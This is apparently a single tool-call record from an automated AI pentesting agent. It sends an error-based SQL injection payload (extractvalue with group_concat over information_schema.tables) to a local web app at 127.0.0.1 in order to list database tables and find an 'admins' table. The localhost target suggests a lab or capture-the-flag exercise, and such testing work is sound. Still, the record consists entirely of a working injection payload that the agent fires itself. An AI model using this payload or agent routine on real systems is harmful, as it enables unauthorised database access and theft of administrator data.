# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 用已确认的 extractvalue 报错通道枚举当前库的表名，定位 admins 表

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5ms, 回显 XPATH syntax error: '~\u003c表清单\u003e' 则获得表名列表；超32字符需分段","directly_call_identifier":"enum_tables_groupconcat","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"category=x' AND extractvalue(1,concat(0x7e,(SELECT group_concat(table_name) FROM information_schema.tables WHERE table_schema=database())))-- -","redirect-times":3,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32867/"},"human_readable_thought":"用已确认的 extractvalue 报错通道枚举当前库的表名，定位 admins 表","identifier":"enum_tables_errorbased","next_movements":[{"id":"sqli_error_echo_extract","op":"doing"},{"id":"enum_admins_structure","op":"doing"}]}
```

